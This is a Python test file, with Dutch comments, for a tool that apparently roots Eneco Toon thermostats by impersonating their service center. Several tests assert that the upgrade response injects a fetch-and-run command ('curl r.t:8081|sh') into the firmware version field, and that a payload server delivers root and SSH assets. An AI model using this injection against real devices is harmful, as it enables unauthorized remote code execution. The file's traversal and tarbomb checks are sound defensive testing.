import hashlib
import io
import json
import socket
import tarfile
import tempfile
import unittest
from pathlib import Path
from unittest.mock import MagicMock, patch

import requests

from toon_root.http_servers import (
    BUNDLED_ASSETS,
    MAX_REQUEST_BODY_BYTES,
    PAYLOAD_BASE_URL_TOKEN,
    ToonRootRuntime,
    fetch_latest_extra_app,
    get_extra_app_info,
)


class HttpServersTests(unittest.TestCase):
    def test_service_center_and_payload_dispatch(self):
        logs: list[str] = []
        statuses: list[str] = []
        events: list[tuple[str, str]] = []

        runtime = ToonRootRuntime(
            laptop_ip="192.168.99.10",
            payload_port=8081,
            payload_cmd="killall -9 qt-gui",
            log_fn=logs.append,
            status_fn=statuses.append,
            on_event_fn=lambda ev, det: events.append((ev, det)),
            listen_ip="127.0.0.1",
            service_center_port=0,
            prefer_latest_extra_apps=False,
        )

        # 1. SelfTest does not mutate Toon progress state or events
        code, _, data = runtime.dispatch_service_center(
            "GET", "/device-token-service/token", "", "127.0.0.1", is_selftest=True
        )
        self.assertEqual(code, 200)
        self.assertIn("access_token", json.loads(data.decode("utf-8")))
        self.assertEqual(events, [])

        # 2. Token endpoint (real)
        code, _, data = runtime.dispatch_service_center(
            "POST", "/device-token-service/token", "", "192.168.99.77"
        )
        self.assertEqual(code, 200)
        self.assertIn("access_token", json.loads(data.decode("utf-8")))

        # 3. Activation info + RegisterQuby
        act_xml = (
            '<action class="request" commonname="eneco-001-999" requestid="12">'
            "<u:getInformationForActivationCode/></action>"
        )
        code, _, data = runtime.dispatch_service_center("POST", "/hcb_config", act_xml, "192.168.99.77")
        self.assertEqual(code, 200)
        self.assertIn("<Success>true</Success>", data.decode("utf-8"))
        self.assertEqual(runtime.commonname, "eneco-001-999")

        reg_xml = '<action class="request" commonname="eneco-001-999" requestid="13"><u:RegisterQuby/></action>'
        code, _, data = runtime.dispatch_service_center("POST", "/hcb_config", reg_xml, "192.168.99.77")
        self.assertEqual(code, 200)
        self.assertIn("<Status>IN_SUPPLY</Status>", data.decode("utf-8"))

        # 3b. Generieke Boxtalk (geen getFriendRequests) vóór GetUpgrade -> CheckFirmwareUpdate eenmalig; getFriendRequests blijft leeg
        fr_xml = '<action class="request" commonname="eneco-001-999" requestid="13b"><u:getFriendRequests/></action>'
        code, _, data = runtime.dispatch_service_center("POST", "/benchmark/friendRequest", fr_xml, "192.168.99.77")
        self.assertEqual(code, 200)
        self.assertEqual(data, b"")

        bt_xml = '<action class="request" commonname="eneco-001-999" requestid="13c"><u:Ping/></action>'
        code, _, data = runtime.dispatch_service_center("POST", "/hcb_config", bt_xml, "192.168.99.77")
        self.assertEqual(code, 200)
        self.assertIn("<Version>99.99.99</Version>", data.decode("utf-8"))

        # 4. GetUpgrade respons (standaard r.t hostnaam) + firmware versie-logging (incl. waarschuwing bij 5.xx.100)
        upg_xml = (
            '<action class="request" uuid="eneco-001-999:hcb_config" commonname="eneco-001-999" requestid="14">'
            "<u:GetUpgrade><Arch>nxt</Arch><Ver>5.49.100</Ver></u:GetUpgrade></action>"
        )
        code, _, data = runtime.dispatch_service_center("POST", "/hcb_config", upg_xml, "192.168.99.77")
        self.assertEqual(code, 200)
        self.assertIn("7.;curl r.t:8081|sh;;", data.decode("utf-8"))
        self.assertTrue(runtime.upgrade_sent)
        self.assertTrue(any("ver=5.49.100" in line for line in logs))
        self.assertTrue(any("AWS IoT / testgroep" in line for line in logs))

        # 4b. Op poort 80 geeft zowel r.t als 1.1 exact 16 tekens in <Ver>
        rt_p80 = ToonRootRuntime(
            laptop_ip="192.168.8.165",
            payload_port=80,
            payload_cmd="true",
            log_fn=lambda _: None,
            status_fn=lambda _: None,
            prefer_latest_extra_apps=False,
        )
        code_80, _, data_80 = rt_p80.dispatch_service_center("POST", "/hcb_config", upg_xml, "192.168.8.171")
        self.assertEqual(code_80, 200)
        self.assertIn("<Ver>7.;curl r.t|sh;;</Ver>", data_80.decode("utf-8"))

        rt_p80.inject_host = "1.1"
        code_11, _, data_11 = rt_p80.dispatch_service_center("POST", "/hcb_config", upg_xml, "192.168.8.171")
        self.assertEqual(code_11, 200)
        self.assertIn("<Ver>7.;curl 1.1|sh;;</Ver>", data_11.decode("utf-8"))

        # 5. Boxtalk ná GetUpgrade geeft leeg 200 OK zodat hcb_config niet opnieuw wordt onderbroken
        code, _, data = runtime.dispatch_service_center("POST", "/hcb_config", bt_xml, "192.168.99.77")
        self.assertEqual(code, 200)
        self.assertEqual(data, b"")

        # 6. Payload endpoint (CRLF -> LF en __PAYLOAD_BASE_URL__ substitutie)
        runtime.payload_cmd = f"#!/bin/sh\r\ncurl {PAYLOAD_BASE_URL_TOKEN}/assets/toon_apply_root.sh\r\n"
        code, ctype, data = runtime.dispatch_payload("/payload.sh", "192.168.99.77")
        self.assertEqual(code, 200)
        self.assertIn("text/x-shellscript", ctype)
        rendered = data.decode("utf-8")
        self.assertNotIn("\r", rendered)
        self.assertIn("http://192.168.99.10:8081/assets/toon_apply_root.sh", rendered)
        self.assertTrue(runtime.payload_delivered)

        rt_p80.payload_cmd = f"#!/bin/sh\ncurl {PAYLOAD_BASE_URL_TOKEN}/assets/toon_apply_root.sh\n"
        code_p11, _, data_p11 = rt_p80.dispatch_payload("/payload.sh", "192.168.8.171")
        self.assertEqual(code_p11, 200)
        self.assertIn("http://1.0.0.1/assets/toon_apply_root.sh", data_p11.decode("utf-8"))

        # 7. Gebundelde assets (dropbear, toon_apply_root.sh, tsc_helper.sh, toonstore, cacert) en path-traversal blokkade
        asset_bytes: dict[str, bytes] = {}
        for asset_name in BUNDLED_ASSETS:
            acode, actype, adata = runtime.dispatch_payload(f"/assets/{asset_name}", "192.168.99.77")
            self.assertEqual(acode, 200, msg=f"Asset ontbreekt: {asset_name}")
            self.assertGreater(len(adata), 2, msg=f"Asset te klein: {asset_name}")
            asset_bytes[asset_name] = adata
            if asset_name.endswith(".sh"):
                self.assertIn("text/x-shellscript", actype)
                self.assertNotIn(b"\r", adata)
                text_sh = adata.decode("utf-8")
                self.assertTrue(text_sh.startswith("#!/bin/sh\n"))
                self.assertNotIn("[[", text_sh)

        self.assertIn("tsc_helper.sh", asset_bytes["toon_apply_root.sh"].decode("utf-8"))
        self.assertIn("install_extra_ui_app", asset_bytes["toon_apply_root.sh"].decode("utf-8"))
        self.assertIn("trigger_extra_ui_switch", asset_bytes["toon_apply_root.sh"].decode("utf-8"))
        self.assertIn("update_nxt_sensors", asset_bytes["tsc_helper.sh"].decode("utf-8"))
        self.assertIn("ensure_hosts_entries", asset_bytes["tsc_helper.sh"].decode("utf-8"))
        self.assertIn(b"BEGIN CERTIFICATE", asset_bytes["cacert.pem"])
        self.assertEqual(asset_bytes["freetoon-version.txt"].decode("utf-8").strip(), "1.0.9")
        self.assertEqual(asset_bytes["retoon-version.txt"].decode("utf-8").strip(), "1.0.18")

        # Host-guard: '/' voor ping.quby.nl/vpn.eneco.toon.eu/feed.hae.int geeft 404 en markeert geen payload_delivered
        rt_host = ToonRootRuntime(
            laptop_ip="192.168.8.165",
            payload_port=80,
            payload_cmd="true",
            log_fn=lambda _: None,
            status_fn=lambda _: None,
        )
        for bad_host in ("ping.quby.nl", "vpn.eneco.toon.eu", "feed.hae.int:80"):
            hcode, _, _, hasset = rt_host.build_payload_response("/", host_header=bad_host)
            self.assertEqual(hcode, 404)
            self.assertEqual(hasset, "__ignored__")
        ok_code, _, _, ok_asset = rt_host.build_payload_response("/", host_header="r.t")
        self.assertEqual(ok_code, 200)
        self.assertIsNone(ok_asset)

        # Firmware resources-<arch>-<ver>.zip cache/proxy test + ongeldige bestandsnamen blokkeren
        with tempfile.TemporaryDirectory() as tmpdir, patch(
            "toon_root.http_servers.CACHE_DIR", Path(tmpdir)
        ), patch("toon_root.http_servers.requests.get") as mock_get:
            fake_zip = MagicMock(status_code=200, content=b"PK\x03\x04dummyzip")
            mock_get.return_value = fake_zip
            zcode, ztype, zdata = runtime.dispatch_payload("/assets/resources-nxt-5.49.16.zip", "192.168.99.77")
            self.assertEqual(zcode, 200)
            self.assertEqual(ztype, "application/zip")
            self.assertEqual(zdata, b"PK\x03\x04dummyzip")
            self.assertTrue((Path(tmpdir) / "resources-nxt-5.49.16.zip").is_file())
            # Tweede aanvraag komt uit lokale cache zonder nieuw netwerkverzoek
            zcode2, _, zdata2 = runtime.dispatch_payload("/assets/resources-nxt-5.49.16.zip", "192.168.99.77")
            self.assertEqual(zcode2, 200)
            self.assertEqual(zdata2, b"PK\x03\x04dummyzip")
            mock_get.assert_called_once()

        bad_code, _, _ = runtime.dispatch_payload("/assets/../gui.py", "192.168.99.77")
        self.assertEqual(bad_code, 404)

    def test_extra_app_latest_fetch_strip_img_and_offline_fallback(self):
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w:gz") as tf:
            for rel, mode, data in (
                ("ToonSoftwareCollective-ReToon-abc/retoon.sh", 0o644, b"#!/bin/sh\necho ok\n"),
                ("ToonSoftwareCollective-ReToon-abc/RetoonApp.qml", 0o644, b"import QtQuick 2.1\n"),
                ("ToonSoftwareCollective-ReToon-abc/version.txt", 0o644, b"1.0.99\n"),
                ("ToonSoftwareCollective-ReToon-abc/img/huge.png", 0o644, b"\x89PNGDUMMY"),
            ):
                ti = tarfile.TarInfo(rel)
                ti.mode = mode
                ti.size = len(data)
                tf.addfile(ti, io.BytesIO(data))
        raw_tar = buf.getvalue()

        with tempfile.TemporaryDirectory() as tmpdir, patch(
            "toon_root.http_servers.CACHE_DIR", Path(tmpdir)
        ):
            def fake_get(url, headers=None, timeout=15.0):
                resp = MagicMock()
                resp.raise_for_status = lambda: None
                if "releases" in url:
                    resp.json.return_value = [
                        {
                            "tag_name": "1.0.99",
                            "prerelease": True,
                            "draft": False,
                            "published_at": "2026-12-01T10:00:00Z",
                            "tarball_url": "https://example.invalid/retoon-1.0.99.tar.gz",
                        }
                    ]
                else:
                    resp.content = raw_tar
                return resp

            runtime = ToonRootRuntime(
                laptop_ip="192.168.99.10",
                payload_port=8081,
                payload_cmd="echo hi",
                log_fn=lambda _: None,
                status_fn=lambda _: None,
                listen_ip="127.0.0.1",
                service_center_port=0,
                prefer_latest_extra_apps=True,
            )

            with patch("toon_root.http_servers.requests.get", side_effect=fake_get):
                vcode, _, vdata = runtime.dispatch_payload("/assets/retoon-version.txt", "192.168.99.77")
                tcode, _, tdata = runtime.dispatch_payload("/assets/retoon.tar.gz", "192.168.99.77")

            self.assertEqual(vcode, 200)
            self.assertEqual(vdata.decode("utf-8").strip(), "1.0.99")
            self.assertEqual(tcode, 200)
            with tarfile.open(fileobj=io.BytesIO(tdata), mode="r:gz") as out_tf:
                names = out_tf.getnames()
                self.assertIn("ToonSoftwareCollective-ReToon-abc/retoon.sh", names)
                self.assertFalse(any("/img/" in n for n in names))
                sh_info = out_tf.getmember("ToonSoftwareCollective-ReToon-abc/retoon.sh")
                self.assertEqual(sh_info.mode & 0o777, 0o755)

            info = get_extra_app_info("retoon", prefer_latest=True)
            self.assertEqual(info["version"], "1.0.99")
            self.assertEqual(info["date"], "2026-12-01")

            # Rate-limit (HTTP 429) houdt bestaande geldige cache heel en geeft nette melding
            def fake_ratelimit(url, headers=None, timeout=15.0):
                resp = MagicMock()
                resp.status_code = 429
                err = requests.HTTPError("429 Too Many Requests", response=resp)
                resp.raise_for_status.side_effect = err
                return resp

            with patch("toon_root.http_servers.requests.get", side_effect=fake_ratelimit):
                ok_rl, rl_meta, rl_msg = fetch_latest_extra_app("retoon")
                self.assertFalse(ok_rl)
                self.assertIn("rate-limit", rl_msg)
                self.assertEqual(rl_meta["version"], "1.0.99")

            # Corrupt cache op schijf wordt automatisch opgeruimd en valt terug op gebundeld
            (Path(tmpdir) / "retoon-latest.tar.gz").write_bytes(b"corrupt-not-gzip")
            with patch("toon_root.http_servers.requests.get", side_effect=requests.ConnectionError("offline")):
                fb_rt2 = ToonRootRuntime(
                    laptop_ip="192.168.99.10",
                    payload_port=8081,
                    payload_cmd="echo hi",
                    log_fn=lambda _: None,
                    status_fn=lambda _: None,
                    prefer_latest_extra_apps=True,
                )
                c2, _, d2 = fb_rt2.dispatch_payload("/assets/retoon-version.txt", "192.168.99.77")
                self.assertEqual(c2, 200)
                self.assertEqual(d2.decode("utf-8").strip(), "1.0.18")
                self.assertFalse((Path(tmpdir) / "retoon-latest.tar.gz").exists())

            # Tarbomb (../pad) en ontbrekende kernbestanden worden afgewezen -> gebundelde fallback
            for bad_name, bad_payload in (
                ("../evil.txt", b"boom"),
                ("ToonSoftwareCollective-ReToon-x/README.md", b"no-app-files"),
            ):
                bad_buf = io.BytesIO()
                with tarfile.open(fileobj=bad_buf, mode="w:gz") as btf:
                    bti = tarfile.TarInfo(bad_name)
                    bti.size = len(bad_payload)
                    btf.addfile(bti, io.BytesIO(bad_payload))
                bad_raw = bad_buf.getvalue()

                def fake_bad_tar(url, headers=None, timeout=15.0):
                    resp = MagicMock()
                    resp.raise_for_status = lambda: None
                    if "releases" in url:
                        resp.json.return_value = [
                            {"tag_name": "9.9.9", "draft": False, "published_at": "2026-12-05T00:00:00Z", "tarball_url": "https://example.invalid/bad.tar.gz"}
                        ]
                    else:
                        resp.content = bad_raw
                    return resp

                with patch("toon_root.http_servers.requests.get", side_effect=fake_bad_tar):
                    ok_bad, bad_meta, _ = fetch_latest_extra_app("retoon")
                    self.assertFalse(ok_bad)
                    self.assertEqual(bad_meta["version"], "1.0.18")
                    self.assertEqual(bad_meta["source"], "bundled")

            # Fallback naar gebundeld wanneer offline & zonder cache
            with tempfile.TemporaryDirectory() as empty_cache, patch(
                "toon_root.http_servers.CACHE_DIR", Path(empty_cache)
            ), patch("toon_root.http_servers.requests.get", side_effect=requests.ConnectionError("offline")):
                ok, fb_meta, _ = fetch_latest_extra_app("retoon")
                self.assertFalse(ok)
                self.assertEqual(fb_meta["source"], "bundled")
                self.assertEqual(fb_meta["version"], "1.0.18")
                fb_rt = ToonRootRuntime(
                    laptop_ip="192.168.99.10",
                    payload_port=8081,
                    payload_cmd="echo hi",
                    log_fn=lambda _: None,
                    status_fn=lambda _: None,
                    prefer_latest_extra_apps=True,
                )
                fcode, _, fdata = fb_rt.dispatch_payload("/assets/retoon-version.txt", "192.168.99.77")
                self.assertEqual(fcode, 200)
                self.assertEqual(fdata.decode("utf-8").strip(), "1.0.18")

    def test_validate_content_length(self):
        self.assertEqual(ToonRootRuntime.validate_content_length(None)[:2], (True, 0))
        self.assertEqual(ToonRootRuntime.validate_content_length("256")[:2], (True, 256))
        self.assertEqual(ToonRootRuntime.validate_content_length("abc")[0:3], (False, 0, 400))
        self.assertEqual(ToonRootRuntime.validate_content_length("-5")[0:3], (False, 0, 400))
        self.assertEqual(
            ToonRootRuntime.validate_content_length(str(MAX_REQUEST_BODY_BYTES + 1))[0:3],
            (False, 0, 413),
        )

    def test_start_and_stop_lifecycle_and_rollback(self):
        runtime = ToonRootRuntime(
            laptop_ip="127.0.0.1",
            payload_port=0,
            payload_cmd="echo hi",
            log_fn=lambda _: None,
            status_fn=lambda _: None,
            listen_ip="127.0.0.1",
            service_center_port=0,
        )
        runtime.start()
        try:
            self.assertTrue(runtime.is_running)
            self.assertIsNotNone(runtime.bound_sc_port)
            self.assertIsNotNone(runtime.bound_payload_port)
            runtime.update_payload_cmd("echo live-update")
            self.assertIn("echo live-update", runtime.render_payload_script())
        finally:
            runtime.stop()

        self.assertFalse(runtime.is_running)

        self.assertIsNone(runtime.bound_sc_port)
        self.assertIsNone(runtime.bound_payload_port)

        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as blocker:
            blocker.bind(("127.0.0.1", 0))
            blocker.listen(1)
            busy_port = blocker.getsockname()[1]

            runtime_conflict = ToonRootRuntime(
                laptop_ip="127.0.0.1",
                payload_port=busy_port,
                payload_cmd="echo hi",
                log_fn=lambda _: None,
                status_fn=lambda _: None,
                listen_ip="127.0.0.1",
                service_center_port=0,
            )
            with self.assertRaises(OSError):
                runtime_conflict.start()

            self.assertIsNone(runtime_conflict.bound_sc_port)
            self.assertIsNone(runtime_conflict.bound_payload_port)

    def test_service_center_port_also_serves_payload_and_supports_shared_port(self):
        events: list[tuple[str, str]] = []

        def _invoke_handler_get(handler_cls, path: str, user_agent: str = "curl/7.50.0") -> bytes:
            out = io.BytesIO()
            req = (
                f"GET {path} HTTP/1.1\r\nHost: 127.0.0.1\r\nUser-Agent: {user_agent}\r\n\r\n"
            ).encode("ascii")

            class _FakeSocket:
                def makefile(self, mode: str, *_args, **_kwargs):
                    return io.BytesIO(req) if "r" in mode else out

                def settimeout(self, _t):
                    pass

                def sendall(self, data: bytes):
                    out.write(data)

            handler_cls(_FakeSocket(), ("192.168.99.77", 54321), None)
            return out.getvalue()

        # 1. Zelfs bij aparte payload_port levert Service Center-poort ook /payload.sh en /assets/*
        runtime_sep = ToonRootRuntime(
            laptop_ip="127.0.0.1",
            payload_port=0,
            payload_cmd=f"#!/bin/sh\necho {PAYLOAD_BASE_URL_TOKEN}\n",
            log_fn=lambda _: None,
            status_fn=lambda _: None,
            on_event_fn=lambda ev, det: events.append((ev, det)),
            listen_ip="127.0.0.1",
            service_center_port=0,
        )
        runtime_sep.start()
        try:
            sc_port = runtime_sep.bound_sc_port
            pl_port = runtime_sep.bound_payload_port
            self.assertIsNotNone(sc_port)
            self.assertIsNotNone(pl_port)
            self.assertNotEqual(sc_port, pl_port)
            assert runtime_sep._sc_server is not None

            raw_pl = _invoke_handler_get(runtime_sep._sc_server.RequestHandlerClass, "/payload.sh").decode("utf-8")
            self.assertIn("200 OK", raw_pl)
            self.assertIn(f"http://127.0.0.1:{pl_port}", raw_pl)
            self.assertTrue(runtime_sep.payload_delivered)
            self.assertIn(("payload_delivered", "192.168.99.77"), events)

            raw_asset = _invoke_handler_get(
                runtime_sep._sc_server.RequestHandlerClass, "/assets/toonstore-version.txt"
            ).decode("utf-8")
            self.assertIn("200 OK", raw_asset)
        finally:
            runtime_sep.stop()

        # 2. Gedeelde poort (payload_port == service_center_port) start maar één HTTP-server
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as probe:
            probe.bind(("127.0.0.1", 0))
            free_shared_port = probe.getsockname()[1]

        runtime_shared = ToonRootRuntime(
            laptop_ip="127.0.0.1",
            payload_port=free_shared_port,
            payload_cmd=f"#!/bin/sh\necho {PAYLOAD_BASE_URL_TOKEN}\n",
            log_fn=lambda _: None,
            status_fn=lambda _: None,
            listen_ip="127.0.0.1",
            service_center_port=free_shared_port,
        )
        runtime_shared.start()
        try:
            self.assertTrue(runtime_shared.is_running)
            self.assertIsNone(runtime_shared._pl_server)
            self.assertEqual(runtime_shared.bound_sc_port, free_shared_port)
            self.assertEqual(runtime_shared.bound_payload_port, free_shared_port)
            assert runtime_shared._sc_server is not None

            raw_tok = _invoke_handler_get(
                runtime_shared._sc_server.RequestHandlerClass, "/device-token-service/token"
            ).decode("utf-8")
            self.assertIn("200 OK", raw_tok)
            self.assertIn("access_token", raw_tok)

            raw_sh = _invoke_handler_get(runtime_shared._sc_server.RequestHandlerClass, "/payload.sh").decode("utf-8")
            self.assertIn("200 OK", raw_sh)
            self.assertIn(f"http://127.0.0.1:{free_shared_port}", raw_sh)

            # GET / met curl User-Agent levert ook payload (voor korte injectie `curl ip:poort|sh`), browser krijgt {}
            raw_curl_root = _invoke_handler_get(
                runtime_shared._sc_server.RequestHandlerClass, "/", user_agent="curl/7.50.0"
            ).decode("utf-8")
            self.assertIn("200 OK", raw_curl_root)
            self.assertIn("#!/bin/sh", raw_curl_root)

            raw_browser_root = _invoke_handler_get(
                runtime_shared._sc_server.RequestHandlerClass, "/", user_agent="Mozilla/5.0"
            ).decode("utf-8")
            self.assertIn("200 OK", raw_browser_root)
            self.assertTrue(raw_browser_root.endswith("{}"))

            # Chunked POST body op Service Center wordt correct geparst
            xml_body = (
                b'<action class="invoke" commonname="toon-chunk" requestid="88">'
                b"<u:GetUpgrade><Arch>nxt</Arch><Ver>4.9.25</Ver></u:GetUpgrade></action>"
            )
            chunked_payload = f"{len(xml_body):x}\r\n".encode("ascii") + xml_body + b"\r\n0\r\n\r\n"
            post_out = io.BytesIO()
            post_req = (
                b"POST /hcb_config HTTP/1.1\r\nHost: 127.0.0.1\r\n"
                b"Transfer-Encoding: chunked\r\n\r\n" + chunked_payload
            )

            class _ChunkedSocket:
                def makefile(self, mode: str, *_args, **_kwargs):
                    return io.BytesIO(post_req) if "r" in mode else post_out

                def settimeout(self, _t):
                    pass

                def sendall(self, data: bytes):
                    post_out.write(data)

            runtime_shared._sc_server.RequestHandlerClass(_ChunkedSocket(), ("192.168.99.77", 54322), None)
            chunk_resp = post_out.getvalue().decode("utf-8")
            self.assertIn("200 OK", chunk_resp)
            self.assertIn(f"7.;curl r.t:{free_shared_port}|sh;;", chunk_resp)
        finally:
            runtime_shared.stop()
        self.assertFalse(runtime_shared.is_running)


if __name__ == "__main__":
    unittest.main()
